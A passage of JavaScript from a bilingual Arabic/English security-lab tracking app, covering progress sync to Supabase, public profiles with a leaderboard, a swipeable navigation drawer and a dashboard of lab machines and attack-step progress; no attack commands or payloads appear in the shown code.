          var merged = remote
            ? L.mergeProgressData(local, remote, new Date().toISOString())
            : local;
          merged.updated_at = new Date().toISOString();
          applyProgress(merged);
          return supabaseRequest('/rest/v1/user_progress?on_conflict=user_id', {
            method: 'POST', token: session.accessToken,
            prefer: 'resolution=merge-duplicates,return=representation',
            body: { user_id: session.user.id, data: merged,
              updated_at: merged.updated_at }
          });
        });
    }).then(function () {
      accountBusy = false;
      authMeta.pendingSync = false;
      authMeta.lastSyncAt = new Date().toISOString();
      authMeta.localUpdatedAt = authMeta.lastSyncAt;
      persistAuth();
      accountMessage = acct('Progress synced.', 'التقدم اتزامن.');
      renderView();
      fetchOwnProfile();
    }).catch(function (err) {
      accountBusy = false;
      authMeta.pendingSync = true; persistAuth();
      accountMessage = acct('Sync failed; changes are queued: ',
        'المزامنة فشلت؛ التغييرات في الانتظار: ') + err.message;
      refreshAccountUi();
    });
  }
  window.addEventListener('online', function () {
    if (authMeta.pendingSync) syncNow(true);
  });

  /* ---------- public profile + leaderboard (v2.15.1) ----------
     Only public profile fields leave the device: username, display
     name, avatar, bio and learning stats. No email, VaultX, secrets
     or laptop-link token are ever sent to the profiles table. */
  var PROFILE_FIELDS = 'user_id,username,display_name,avatar_emoji,' +
    'avatar_color,bio,xp,level,progress_percent,ctf_points,' +
    'badges_count,updated_at';
  var AVATAR_EMOJIS = ['🥷', '💀', '🐧', '🛡️', '⚡', '🔥', '🎯', '👾',
    '🤖', '🦊', '🐺', '🦅'];
  var AVATAR_COLORS = ['#22c55e', '#38bdf8', '#a78bfa', '#f43f5e',
    '#f59e0b', '#2dd4bf', '#e879f9', '#facc15'];
  var publicProfile = null;
  var profileLoadedFor = '';
  var profileBusy = false;
  var profileMessage = '';
  var profileSetupNeeded = false;
  var profileDraft = { username: '', displayName: '', bio: '',
    avatarEmoji: '🥷', avatarColor: '#22c55e' };
  var profileStatsTimer = null;
  var leaderboardState = { rows: null, loading: false, error: '',
    setupNeeded: false, loaded: false };
  try {
    var cachedProfile = JSON.parse(
      localStorage.getItem(AUTH_KEY + '.profile') || 'null');
    if (authSession && cachedProfile &&
        cachedProfile.user_id === authSession.user.id) {
      publicProfile = cachedProfile;
      profileLoadedFor = authSession.user.id;
    }
  } catch (e) { /* no cached profile */ }
  function persistPublicProfile() {
    try {
      if (publicProfile) {
        localStorage.setItem(AUTH_KEY + '.profile',
          JSON.stringify(publicProfile));
      } else {
        localStorage.removeItem(AUTH_KEY + '.profile');
      }
    } catch (e) { /* cache only */ }
  }
  var _statsCache = { revision: -1, value: null };
  function profileStats() {
    if (_statsCache.revision !== stateRevision) {
      _statsCache = { revision: stateRevision,
        value: L.computeProfileStats(state) };
    }
    return _statsCache.value;
  }
  function isProfilesSetupError(err) {
    var text = String((err && (err.message + ' ' + (err.code || '') +
      ' ' + (err.details || ''))) || '');
    return /PGRST202|PGRST205|42P01|schema cache|relation .* does not exist|could not find the (table|function)|refresh_my_profile_stats/i
      .test(text);
  }
  function profilesSetupText() {
    return acct(
      'The leaderboard is almost ready: the profile security update still needs to be installed once in Supabase. Ask Ibrahim to run the new v2.15 security SQL from supabase/schema.sql, then refresh.',
      'الليدربورد قرب يجهز: تحديث أمان البروفايل لسه محتاج يتركب مرة واحدة في Supabase. خلي إبراهيم يشغّل SQL الأمان الجديد v2.15 من supabase/schema.sql وبعدين حدّث.');
  }
  function refreshProfileUi() {
    renderNav();
    if (ui.view === 'profile' || ui.view === 'leaderboard' ||
        ui.view === 'dashboard') {
      renderView();
    }
  }
  function updateProfileStats() {
    if (!authSession || !publicProfile || profileSetupNeeded) {
      return Promise.resolve(false);
    }
    var generation = authGeneration;
    var userId = authSession.user.id;
    /* Stats are computed server-side from synced progress by a
       SECURITY DEFINER RPC. The client cannot PATCH xp/level/etc. */
    return ensureFreshSession().then(function (session) {
      return supabaseRequest('/rest/v1/rpc/refresh_my_profile_stats', {
        method: 'POST', token: session.accessToken, body: {}
      });
    }).then(function (rows) {
      if (generation !== authGeneration || !authSession ||
          authSession.user.id !== userId) return false;
      var row = Array.isArray(rows) ? rows[0] : rows;
      if (row && row.user_id === userId) {
        publicProfile = row;
        persistPublicProfile();
        renderNav();
      }
      return true;
    }).catch(function (err) {
      if (isProfilesSetupError(err)) {
        profileSetupNeeded = true;
        profileMessage = profilesSetupText();
      }
      return false;
    });
  }
  function scheduleProfileStats() {
    if (!authSession || !publicProfile) return;
    clearTimeout(profileStatsTimer);
    profileStatsTimer = setTimeout(updateProfileStats, 3000);
  }
  function fetchOwnProfile() {
    if (!accountConfigured() || !authSession) return Promise.resolve(null);
    var userId = authSession.user.id;
    var generation = authGeneration;
    return ensureFreshSession().then(function (session) {
      return supabaseRequest('/rest/v1/profiles?select=' +
        PROFILE_FIELDS + '&user_id=eq.' +
        encodeURIComponent(session.user.id), {
          token: session.accessToken
        });
    }).then(function (rows) {
      if (generation !== authGeneration || !authSession ||
          authSession.user.id !== userId) return null;
      profileSetupNeeded = false;
      profileLoadedFor = userId;
      publicProfile = (rows && rows[0]) || null;
      persistPublicProfile();
      if (publicProfile) {
        profileDraft = { username: publicProfile.username || '',
          displayName: publicProfile.display_name || '',
          bio: publicProfile.bio || '',
          avatarEmoji: publicProfile.avatar_emoji || '🥷',
          avatarColor: publicProfile.avatar_color || '#22c55e' };
        return updateProfileStats().then(function () {
          refreshProfileUi();
          return publicProfile;
        });
      }
      refreshProfileUi();
      return null;
    }).catch(function (err) {
      if (generation !== authGeneration) return null;
      profileLoadedFor = userId;
      if (isProfilesSetupError(err)) {
        profileSetupNeeded = true;
        profileMessage = profilesSetupText();
      }
      refreshProfileUi();
      return null;
    });
  }
  function captureProfileDraft() {
    if ($('publicUsername')) {
      profileDraft.username = $('publicUsername').value;
    }
    if ($('publicDisplayName')) {
      profileDraft.displayName = $('publicDisplayName').value;
    }
    if ($('publicBio')) profileDraft.bio = $('publicBio').value;
  }
  function savePublicProfile() {
    if (!authSession || profileBusy) return;
    captureProfileDraft();
    var checked = L.validateUsername(profileDraft.username);
    var displayName = profileDraft.displayName.trim();
    var bio = profileDraft.bio.trim();
    if (!checked.ok) {
      profileMessage = checked.error === 'reserved-username'
        ? acct('That username is reserved. Try another one.',
            'اسم المستخدم ده محجوز. جرّب اسم تاني.')
        : acct(
          'Username must be 3–20 characters, start with a letter, and use only English letters, numbers or underscore.',
          'اسم المستخدم لازم 3–20 حرف، يبدأ بحرف، ويكون حروف إنجليزي وأرقام أو _ بس.');
      renderProfile(); translateActive(); return;
    }
    var checkedText = L.validatePublicProfileText(displayName, bio);
    if (!checkedText.ok) {
      profileMessage = acct(
        'Display name must be 40 characters or less and bio 160 or less, with no links or control characters.',
        'اسم العرض 40 حرف بالكتير والبايو 160 بالكتير، من غير لينكات أو حروف تحكم.');
      renderProfile(); translateActive(); return;
    }
    displayName = checkedText.displayName;
    bio = checkedText.bio;
    if (AVATAR_EMOJIS.indexOf(profileDraft.avatarEmoji) === -1) {
      profileDraft.avatarEmoji = '🥷';
    }
    if (AVATAR_COLORS.indexOf(profileDraft.avatarColor) === -1) {
      profileDraft.avatarColor = '#22c55e';
    }
    profileBusy = true;
    profileMessage = acct('Saving your profile…', 'بنحفظ بروفايلك…');
    renderProfile(); translateActive();
    ensureFreshSession().then(function (session) {
      return supabaseRequest('/rest/v1/profiles?on_conflict=user_id', {
        method: 'POST', token: session.accessToken,
        prefer: 'resolution=merge-duplicates,return=representation',
        body: { user_id: session.user.id, username: checked.username,
          display_name: displayName || checked.username,
          avatar_emoji: profileDraft.avatarEmoji,
          avatar_color: profileDraft.avatarColor, bio: bio }
      });
    }).then(function (rows) {
      publicProfile = (rows && rows[0]) || publicProfile;
      return updateProfileStats().then(function () { return rows; });
    }).then(function (rows) {
      profileBusy = false;
      profileSetupNeeded = false;
      publicProfile = (rows && rows[0]) || publicProfile;
      profileLoadedFor = authSession.user.id;
      persistPublicProfile();
      leaderboardState.loaded = false;
      profileMessage = acct('Profile saved. You are on the leaderboard now.',
        'البروفايل اتحفظ. إنت دلوقتي في الليدربورد.');
      refreshProfileUi();
    }).catch(function (err) {
      profileBusy = false;
      if (isProfilesSetupError(err)) {
        profileSetupNeeded = true;
        profileMessage = profilesSetupText();
      } else if (err.status === 409 ||
          /duplicate|unique|23505/i.test(err.message + ' ' +
            (err.code || '') + ' ' + (err.details || ''))) {
        profileMessage = acct(
          'That username is already taken. Try another one.',
          'اسم المستخدم ده متاخد. جرّب اسم تاني.');
      } else {
        profileMessage = acct('Could not save profile: ',
          'مش قادر أحفظ البروفايل: ') + err.message;
      }
      renderProfile(); translateActive();
    });
  }
  function fetchLeaderboard() {
    if (leaderboardState.loading) return;
    leaderboardState.loading = true;
    leaderboardState.error = '';
    if (ui.view === 'leaderboard') {
      renderLeaderboard(); translateActive();
    }
    supabaseRequest('/rest/v1/profiles?select=' + PROFILE_FIELDS +
      '&order=xp.desc,ctf_points.desc,progress_percent.desc&limit=50')
      .then(function (rows) {
        leaderboardState.rows = L.rankProfiles(rows || []);
        leaderboardState.setupNeeded = false;
        leaderboardState.loaded = true;
        leaderboardState.loading = false;
        if (ui.view === 'leaderboard') refreshProfileUi();
      }).catch(function (err) {
        leaderboardState.loading = false;
        leaderboardState.loaded = true;
        if (isProfilesSetupError(err)) {
          leaderboardState.setupNeeded = true;
          leaderboardState.rows = null;
        } else {
          leaderboardState.error = err.message;
        }
        if (ui.view === 'leaderboard') refreshProfileUi();
      });
  }
  function avatarHtml(profile, sizeClass) {
    var color = /^#[0-9a-fA-F]{6}$/.test(profile.avatar_color || '')
      ? profile.avatar_color : '#22c55e';
    var emoji = AVATAR_EMOJIS.indexOf(profile.avatar_emoji) !== -1
      ? profile.avatar_emoji : '🥷';
    return '<span class="profile-avatar ' + (sizeClass || '') +
      '" style="background:' + color + '" aria-hidden="true">' +
      esc(emoji) + '</span>';
  }
  function profileStatsHtml(stats) {
    var nextText = stats.level >= 50
      ? acct('Max level reached', 'وصلت لأعلى مستوى')
      : acct('Next level at ', 'المستوى الجاي عند ') +
        stats.nextLevelXp + ' XP';
    return '<div class="profile-stats">' +
      '<div><strong>' + stats.xp + '</strong><span>XP</span></div>' +
      '<div><strong>' + acct('Level ', 'مستوى ') + stats.level +
        '</strong><span>' + esc(nextText) + '</span></div>' +
      '<div><strong>' + stats.progress_percent + '%</strong><span>' +
        acct('Progress', 'التقدم') + '</span></div>' +
      '<div><strong>' + stats.ctf_points + '</strong><span>' +
        acct('CTF points', 'نقاط CTF') + '</span></div>' +
      '<div><strong>' + stats.badges_count + '</strong><span>' +
        acct('Badges', 'شارات') + '</span></div></div>' +
      '<div class="progress profile-level-progress"><div style="width:' +
        stats.levelProgressPercent + '%"></div></div>' +
      '<p class="muted account-note">' + acct(
        'XP: 10 per completed step + 100 per completed machine + 2 per CTF point + 50 per badge. Level n starts at 100×(n−1)² XP.',
        'الـXP: ‏10 لكل خطوة خلصتها + 100 لكل ماشين كاملة + 2 لكل نقطة CTF + 50 لكل شارة. المستوى n بيبدأ عند 100×(n−1)² XP.') +
      '</p>';
  }
  function renderProfile() {
    var stats = profileStats();
    var preview = publicProfile || {
      username: profileDraft.username || 'username',
      display_name: profileDraft.displayName ||
        state.profile.name || acct('Your name', 'اسمك'),
      avatar_emoji: profileDraft.avatarEmoji,
      avatar_color: profileDraft.avatarColor, bio: profileDraft.bio };
    var html = '<div class="card glass hero profile-hero">' +
      avatarHtml(preview, 'profile-avatar-large') +
      '<div class="hero-text"><h3>' + esc(preview.display_name) +
      '</h3><p class="muted" dir="ltr">@' + esc(preview.username) +
      '</p>' + (preview.bio
        ? '<p class="muted">' + esc(preview.bio) + '</p>' : '') +
      profileStatsHtml(stats) + '</div></div>';
    if (profileMessage) {
      html += '<p class="account-message" role="status">' +
        esc(profileMessage) + '</p>';
    }
    if (profileSetupNeeded) {
      html += '<div class="card glass"><h3>🛠️ ' +
        acct('One setup step left', 'فاضل خطوة تجهيز واحدة') +
        '</h3><p class="muted">' + esc(profilesSetupText()) +
        '</p></div>';
    }
    if (!authSession) {
      html += '<div class="card glass"><h3>👤 ' +
        acct('Create your public profile', 'اعمل بروفايلك العام') +
        '</h3><p class="muted">' + acct(
          'Sign in first, then choose a username and avatar so your level and XP appear on the leaderboard. Guests can still view the leaderboard, and your email is never shown publicly.',
          'سجل دخول الأول، وبعدين اختار اسم مستخدم وأفاتار عشان مستواك والـXP يظهروا في الليدربورد. الضيف يقدر يشوف الليدربورد، وإيميلك عمره ما بيظهر للناس.') +
        '</p><div class="account-actions">' +
        '<button type="button" class="btn btn-primary" data-action="nav" data-view="settings">' +
          acct('Sign in', 'تسجيل دخول') + '</button>' +
        '<button type="button" class="btn" data-action="nav" data-view="leaderboard">' +
          acct('View leaderboard', 'شوف الليدربورد') +
        '</button></div></div>';
      $('view-profile').innerHTML = html;
      return;
    }
    if (!publicProfile && !profileSetupNeeded) {
      html += '<div class="card glass"><h3>🏆 ' +
        acct('Choose your username to join the leaderboard',
          'اختار اسم المستخدم عشان تدخل الليدربورد') +
        '</h3><p class="muted">' + acct(
          'Your progress is already synced. Pick a unique username below and your XP will be published automatically.',
          'تقدمك متزامن خلاص. اختار اسم مستخدم فريد تحت والـXP بتاعك هيتنشر لوحده.') +
        '</p></div>';
    }
    if (!profileDraft.username && publicProfile) {
      profileDraft = { username: publicProfile.username || '',
        displayName: publicProfile.display_name || '',
        bio: publicProfile.bio || '',
        avatarEmoji: publicProfile.avatar_emoji || '🥷',
        avatarColor: publicProfile.avatar_color || '#22c55e' };
    }
    if (!profileDraft.displayName && !publicProfile) {
      profileDraft.displayName = state.profile.name || '';
    }
    html += '<div class="card glass"><h3>✏️ ' +
      acct('Edit public profile', 'عدّل بروفايلك العام') + '</h3>' +
      '<div class="field"><label for="publicUsername">' +
        acct('Username (unique, English letters/numbers/_)',
          'اسم المستخدم (فريد، حروف إنجليزي وأرقام و_)') +
        '</label><input id="publicUsername" type="text" dir="ltr" ' +
        'autocomplete="username" maxlength="20" value="' +
        esc(profileDraft.username) + '"></div>' +
      '<div class="field"><label for="publicDisplayName">' +
        acct('Display name', 'اسم العرض') +
        '</label><input id="publicDisplayName" type="text" maxlength="40" value="' +
        esc(profileDraft.displayName) + '"></div>' +
      '<div class="field"><label for="publicBio">' +
        acct('Short bio (optional)', 'بايو قصير (اختياري)') +
        '</label><textarea id="publicBio" maxlength="160">' +
        esc(profileDraft.bio) + '</textarea></div>' +
      '<p class="muted">' + acct('Avatar', 'الأفاتار') + '</p>' +
      '<div class="avatar-picker">' + AVATAR_EMOJIS.map(function (emoji) {
        return '<button type="button" class="avatar-choice' +
          (profileDraft.avatarEmoji === emoji ? ' active' : '') +
          '" data-action="profile-avatar" data-emoji="' + emoji +
          '" aria-label="' + esc(acct('Choose avatar ', 'اختار أفاتار ') +
            emoji) + '">' + emoji + '</button>';
      }).join('') + '</div>' +
      '<p class="muted">' + acct('Avatar color', 'لون الأفاتار') + '</p>' +
      '<div class="avatar-picker">' + AVATAR_COLORS.map(function (color) {
        return '<button type="button" class="color-choice' +
          (profileDraft.avatarColor === color ? ' active' : '') +
          '" style="background:' + color +
          '" data-action="profile-color" data-color="' + color +
          '" aria-label="' + esc(acct('Choose color ', 'اختار لون ') +
            color) + '"></button>';
      }).join('') + '</div>' +
      '<div class="account-actions">' +
      '<button type="button" class="btn btn-primary" data-action="profile-save"' +
        (profileBusy ? ' disabled' : '') + '>' +
        acct('Save profile', 'احفظ البروفايل') + '</button>' +
      '<button type="button" class="btn" data-action="nav" data-view="leaderboard">' +
        acct('View leaderboard', 'شوف الليدربورد') +
      '</button></div>' +
      '<p class="muted account-note">' + acct(
        'Only your username, display name, avatar, bio and learning stats are public. Your email, VaultX and secrets stay private.',
        'اللي بيظهر للناس هو اسم المستخدم واسم العرض والأفاتار والبايو وإحصائيات التعلم بس. إيميلك والخزنة والأسرار خاصة.') +
      '</p></div>';
    $('view-profile').innerHTML = html;
  }
  function renderLeaderboard() {
    var html = '<div class="card glass hero"><div class="hero-text">' +
      '<h3>🏆 ' + acct('CyberLab leaderboard', 'ليدربورد CyberLab') +
      '</h3><p class="muted">' + acct(
        'Top 50 by XP, then CTF points and progress. Finish steps, machines, CTF challenges and badges to climb.',
        'أعلى 50 حسب الـXP، وبعدين نقاط CTF والتقدم. خلّص خطوات وماشينز وتحديات CTF وشارات عشان تطلع.') +
      '</p></div><button type="button" class="btn btn-primary" ' +
      'data-action="leaderboard-refresh"' +
      (leaderboardState.loading ? ' disabled' : '') + '>' +
      acct('Refresh', 'حدّث') + '</button></div>';
    if (leaderboardState.loading && !leaderboardState.rows) {
      html += '<div class="card glass"><p class="muted">' +
        acct('Loading leaderboard…', 'بنحمّل الليدربورد…') + '</p></div>';
    } else if (leaderboardState.setupNeeded) {
      html += '<div class="card glass"><h3>🛠️ ' +
        acct('One setup step left', 'فاضل خطوة تجهيز واحدة') +
        '</h3><p class="muted">' + esc(profilesSetupText()) +
        '</p></div>';
    } else if (leaderboardState.error) {
      html += '<div class="card glass"><h3>⚠️ ' +
        acct('Could not load the leaderboard',
          'مش قادر أحمّل الليدربورد') + '</h3><p class="muted">' +
        esc(leaderboardState.error) + '</p></div>';
    } else if (!leaderboardState.rows || !leaderboardState.rows.length) {
      html += '<div class="card glass"><h3>🏁 ' +
        acct('No profiles yet', 'لسه مفيش بروفايلات') +
        '</h3><p class="muted">' + acct(
          'Be the first: sign in, create your profile, and take the top spot.',
          'خليك الأول: سجل دخول، اعمل بروفايلك، وخد المركز الأول.') +
        '</p><div class="account-actions">' +
        '<button type="button" class="btn btn-primary" data-action="nav" data-view="profile">' +
        acct('Create my profile', 'اعمل بروفايلي') +
        '</button></div></div>';
    } else {
      html += '<div class="leaderboard-list">' +
        leaderboardState.rows.map(function (row) {
          var medal = row.rank === 1 ? '🥇' : row.rank === 2 ? '🥈'
            : row.rank === 3 ? '🥉' : '#' + row.rank;
          var mine = authSession &&
            row.user_id === authSession.user.id;
          return '<article class="card glass leaderboard-row' +
            (mine ? ' leaderboard-mine' : '') + '">' +
            '<div class="leaderboard-rank">' + medal + '</div>' +
            avatarHtml(row, '') +
            '<div class="leaderboard-main"><strong>' +
              esc(row.display_name || row.username) +
              (mine ? ' <span class="badge status-rooted">' +
                acct('You', 'إنت') + '</span>' : '') +
              '</strong><span class="muted" dir="ltr">@' +
              esc(row.username) + '</span>' +
              (row.bio ? '<span class="muted">' + esc(row.bio) +
                '</span>' : '') +
              '<span class="muted">' + acct('Level ', 'مستوى ') +
                (Number(row.level) || 1) + ' · ' +
                (Number(row.progress_percent) || 0) + '% ' +
                acct('progress', 'تقدم') + ' · 🏁 ' +
                (Number(row.ctf_points) || 0) + ' · 🏅 ' +
                (Number(row.badges_count) || 0) + '</span></div>' +
            '<div class="leaderboard-xp"><strong>' +
              (Number(row.xp) || 0) + '</strong><span>XP</span></div>' +
            '</article>';
        }).join('') + '</div>';
    }
    $('view-leaderboard').innerHTML = html;
  }


  function translateActive() {
    if (currentLang() !== 'en') return;
    translateDom($('view-' + ui.view));
    translateDom(document.querySelector('.topbar'));
    translateDom($('drawer'));
    translateDom($('toast'));
  }
  function translateDom(root) {
    if (currentLang() !== 'en' || !root) return;
    var walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
    var node;
    while ((node = walker.nextNode())) {
      var text = node.nodeValue;
      var trimmed = text.trim();
      if (trimmed && I18N_EN[trimmed]) {
        node.nodeValue = text.replace(trimmed, I18N_EN[trimmed]);
      } else if (trimmed && /[\u0600-\u06FF]/.test(trimmed)) {
        node.nodeValue = trText(text);
      }
    }
    root.querySelectorAll('[placeholder]').forEach(function (el) {
      el.placeholder = trText(el.placeholder);
    });
    root.querySelectorAll('[aria-label]').forEach(function (el) {
      el.setAttribute('aria-label', trText(el.getAttribute('aria-label')));
    });
  }

  var _navSignature = '';
  function renderNav() {
    var active = ui.view === 'machine' ? 'machines' : ui.view;
    var signature = [currentLang(), state.profile.name || '',
      authSession ? authSession.user.id : '',
      publicProfile ? [publicProfile.username, publicProfile.display_name,
        publicProfile.avatar_emoji, publicProfile.avatar_color,
        publicProfile.level].join('|') : '',
      syncStatusText()].join('::');
    if (signature !== _navSignature || !$('drawerNav').children.length) {
      _navSignature = signature;
      $('drawerNav').innerHTML = VIEWS.map(function (v) {
        return '<button type="button" class="drawer-item' +
          (active === v.id ? ' active' : '') + '" data-action="nav" data-view="' + v.id +
          '" aria-label="' + esc(v.label) + '">' +
          '<span class="drawer-icon" aria-hidden="true">' + v.icon + '</span>' +
          '<span class="drawer-label">' + esc(v.label) + '</span>' +
          '<span class="drawer-sub">' + esc(v.sub) + '</span></button>';
      }).join('');
      var dn = $('drawerName');
      var dav = $('drawerAvatar');
      if (publicProfile) {
        if (dn) dn.textContent = (publicProfile.display_name ||
          publicProfile.username) + ' · @' + publicProfile.username +
          ' · ' + acct('Level ', 'مستوى ') + (Number(publicProfile.level) || 1);
        if (dav) {
          dav.textContent = publicProfile.avatar_emoji || '🥷';
          dav.style.background = /^#[0-9a-fA-F]{6}$/.test(
            publicProfile.avatar_color || '')
            ? publicProfile.avatar_color : '';
        }
      } else {
        if (dn) dn.textContent = state.profile.name || 'إبراهيم';
        if (dav) { dav.textContent = '>_'; dav.style.background = ''; }
      }
      var da = $('drawerAccount');
      if (da) da.innerHTML = drawerAccountHtml();
      var dc = $('drawerContact');
      if (dc) dc.innerHTML = contactButtonsHtml('contact-actions-drawer');
    } else {
      Array.prototype.forEach.call($('drawerNav').children, function (btn) {
        btn.classList.toggle('active', btn.dataset.view === active);
      });
    }
  }
  /* Drawer state: progress 0 (closed) .. 1 (open) so a drag can move it
     with the finger and settle smoothly on release. */
  var drawerState = { open: false, progress: 0, drag: null,
    suppressClickUntil: 0, hideScrimTimer: 0 };
  var _drawerWidth = 0;
  function drawerWidth() {
    if (!_drawerWidth) {
      _drawerWidth = $('drawer').offsetWidth ||
        Math.min((window.innerWidth || 360) * 0.84, 324);
    }
    return _drawerWidth;
  }
  window.addEventListener('resize', function () { _drawerWidth = 0; },
    { passive: true });
  function applyDrawerProgress(progress) {
    progress = Math.max(0, Math.min(1, progress));
    drawerState.progress = progress;
    var w = drawerWidth();
    $('drawer').style.transform =
      'translate3d(' + (-(1 - progress) * (w + 14)).toFixed(1) + 'px,0,0)';
    var scrim = $('drawerScrim');
    if (progress > 0) {
      scrim.classList.remove('hidden');
      scrim.style.opacity = String(progress);
      scrim.style.pointerEvents = progress > 0.02 ? 'auto' : 'none';
    } else {
      scrim.style.opacity = '0';
      scrim.style.pointerEvents = 'none';
    }
    var handle = $('drawerHandle');
    if (handle) {
      handle.style.opacity = String(1 - progress);
      handle.style.transform =
        'translate3d(' + (-16 * progress).toFixed(1) + 'px,0,0)';
      handle.style.pointerEvents = progress > 0.5 ? 'none' : 'auto';
    }
    if (progress > 0) $('drawer').setAttribute('aria-hidden', 'false');
  }
  function settleDrawer(open) {
    drawerState.open = open;
    $('drawer').classList.remove('dragging');
    $('drawerScrim').classList.remove('dragging');
    document.body.classList.remove('drawer-dragging');
    $('drawer').classList.toggle('open', open);
    $('drawer').setAttribute('aria-hidden', open ? 'false' : 'true');
    $('menuBtn').setAttribute('aria-expanded', open ? 'true' : 'false');
    document.body.classList.toggle('drawer-open', open);
    void $('drawer').offsetWidth; /* reflow so the settle transition runs */
    applyDrawerProgress(open ? 1 : 0);
    clearTimeout(drawerState.hideScrimTimer);
    if (!open) {
      drawerState.hideScrimTimer = setTimeout(function () {
        if (!drawerState.open && drawerState.progress === 0) {
          $('drawerScrim').classList.add('hidden');
        }
      }, 330);
    }
  }
  function setDrawer(open) { settleDrawer(!!open); }
  function drawerIsOpen() { return drawerState.open; }
  function go(view) {
    var previous = ui.view;
    ui.view = view;
    if (previous && previous !== view) {
      var oldView = $('view-' + previous);
      if (oldView) oldView.innerHTML = '';
    }
    ['dashboard', 'machines', 'machine', 'scan', 'commands', 'vault', 'achievements', 'profile', 'leaderboard', 'settings']
      .forEach(function (id) { $('view-' + id).classList.toggle('hidden', id !== view); });
    var meta = VIEWS.find(function (v) { return v.id === view; }) ||
      { label: 'الماشين', sub: 'الخدمات وخطوات الهجوم والتقرير' };
    $('viewTitle').textContent = meta.label;
    $('viewSub').textContent = meta.sub;
    setDrawer(false);
    renderNav();
    renderView();
    if (view === 'leaderboard' && !leaderboardState.loaded) {
      fetchLeaderboard();
    }
    if (view === 'profile' && authSession &&
        profileLoadedFor !== authSession.user.id) {
      fetchOwnProfile();
    }
    window.scrollTo({ top: 0 });
  }
  var touchStart = null;
  document.addEventListener('touchstart', function (e) {
    var t = e.changedTouches[0];
    touchStart = { x: t.clientX, y: t.clientY, target: e.target };
  }, { passive: true });
  document.addEventListener('touchend', function (e) {
    if (!touchStart || drawerIsOpen() || touchStart.x < 64 ||
        !$('modalBackdrop').classList.contains('hidden')) return;
    var t = e.changedTouches[0];
    var dx = t.clientX - touchStart.x, dy = t.clientY - touchStart.y;
    var el = touchStart.target;
    touchStart = null;
    if (Math.abs(dx) < 72 || Math.abs(dy) > 64) return;
    if (el.closest && el.closest('.chips,input,textarea,select,.modal,.cmd,.report-box')) return;
    var order = VIEWS.map(function (v) { return v.id; });
    var idx = order.indexOf(ui.view === 'machine' ? 'machines' : ui.view);
    var next = dx < 0 ? idx + 1 : idx - 1;
    if (next >= 0 && next < order.length) go(order[next]);
  }, { passive: true });

  function statCard(title, num, sub, percent) {
    return '<div class="card glass" style="margin:0"><div class="muted">' + esc(title) + '</div>' +
      '<div class="stat-num">' + esc(num) + '</div><div class="muted">' + esc(sub) + '</div>' +
      '<div class="progress"><div style="width:' + Math.max(0, Math.min(100, percent)) + '%"></div></div></div>';
  }
  function riskBadge(level) {
    var safe = ['critical', 'high', 'medium', 'low', 'info']
      .indexOf(level) !== -1 ? level : 'info';
    return '<span class="badge risk risk-' + safe + '">' + safe + '</span>';
  }
  function cmdHtml(cmd, ip) {
    var filled = L.fillIp(cmd, ip);
    return '<div class="cmd"><code>' + esc(filled) + '</code>' +
      '<button type="button" class="copy-btn" data-action="copy-cmd" data-cmd="' + esc(filled) +
      '">نسخ</button></div>';
  }

  /* ---------- dashboard ---------- */
  function renderDashboard() {
    var totalSteps = 0, doneSteps = 0, rooted = 0;
    state.machines.forEach(function (m) {
      var p = L.machineProgress(m);
      totalSteps += p.total; doneSteps += p.done;
      if (m.status === 'rooted') rooted++;
    });
    var percent = totalSteps ? Math.round((doneSteps / totalSteps) * 100) : 0;
    var vaultState = !state.vault.verifier ? 'لسه ما اتعملتش'
      : vaultSession.password ? 'مفتوحة دلوقت' : 'مقفولة وآمنة';
    var name = state.profile.name ? 'أهلًا ' + esc(state.profile.name) : 'أهلًا';
    var recent = state.machines.slice(0, 8);
    var ring = 'background:conic-gradient(var(--accent) ' + percent +
      '%, rgba(255,255,255,.12) ' + percent + '%)';
    $('view-dashboard').innerHTML =
      '<div class="card glass hero">' +
        '<div class="hero-text"><h2>' + name + ' &gt;_</h2>' +
        '<p class="muted">اللاب والفحص والخزنة المشفرة في برنامج واحد.<br>' +
        'اشتغل بس على ماشينز وشبكات بتاعتك أو مصرح لك تختبرها.</p>' +
        (publicProfile
          ? '<button type="button" class="profile-chip" data-action="nav" data-view="profile">' +
            avatarHtml(publicProfile, 'profile-avatar-small') +
            '<span dir="ltr">@' + esc(publicProfile.username) + '</span>' +
            '<strong>' + acct('Level ', 'مستوى ') +
              (Number(publicProfile.level) || 1) + ' · ' +
              (Number(publicProfile.xp) || 0) + ' XP</strong></button>'
          : authSession
            ? '<button type="button" class="profile-chip" data-action="nav" data-view="profile">🏆 ' +
              acct('Create your profile and join the leaderboard',
                'اعمل بروفايلك وادخل الليدربورد') + '</button>'
            : '') +
        '</div>' +
        '<div class="ring" style="' + ring + '" role="img" aria-label="تقدم خطوات الهجوم ' +
          percent + '%"><div class="ring-hole"><strong>' + percent + '%</strong>' +
          '<span>خطواتك</span></div></div>' +
      '</div>' +
      '<div class="quick-grid">' +
        '<button type="button" class="quick-tile glass" data-action="add-machine">' +
          '<span class="quick-icon">🖥️</span><span>ماشين جديدة</span></button>' +
        '<button type="button" class="quick-tile glass" data-action="nav" data-view="scan">' +
          '<span class="quick-icon">📡</span><span>افحص شبكة</span></button>' +
        '<button type="button" class="quick-tile glass" data-action="nav" data-view="commands">' +
          '<span class="quick-icon">⌨️</span><span>الأوامر</span></button>' +
        '<button type="button" class="quick-tile glass" data-action="nav" data-view="vault">' +
          '<span class="quick-icon">🔐</span><span>الخزنة</span></button>' +
      '</div>' +
      '<div class="grid grid-stats">' +
        statCard('ماشينز اللاب', String(state.machines.length), rooted + ' خلصتها', state.machines.length ? (rooted / state.machines.length) * 100 : 0) +
        statCard('خطوات الهجوم', doneSteps + '/' + totalSteps, percent + '% من خطواتك', percent) +
        statCard('الخزنة', (state.vault.count || 0) + ' ملاحظة', vaultState, state.vault.verifier ? 100 : 0) +
        statCard('أوامر جاهزة', String(L.COMMANDS.length), 'في مكتبة الأوامر', 100) +
      '</div>' +
      '<div class="card glass section-card"><h3 class="section-title">ماشينزك بترتيبك</h3>' +
      (recent.length ? recent.map(machineCard).join('')
        : '<div class="empty">لسه مفيش ماشينز.<br><button type="button" class="btn btn-primary" data-action="add-machine" style="margin-top:12px">ضيف أول ماشين</button></div>') +
      '</div>';
  }

  /* ---------- machines ---------- */
  function machineCard(m) {
    var p = L.machineProgress(m);
    var score = L.riskScore(m.services);
    return '<article class="task" data-machine-card="' + esc(m.id) + '"><div class="task-main">' +
      '<div class="task-title-row"><button type="button" class="drag-handle" ' +
      'data-drag-machine="' + esc(m.id) + '" aria-label="اسحب لترتيب الماشين">⠿</button>' +
      '<div class="task-title">' + esc(m.name) + '</div></div>' +
      '<div class="task-meta">' +
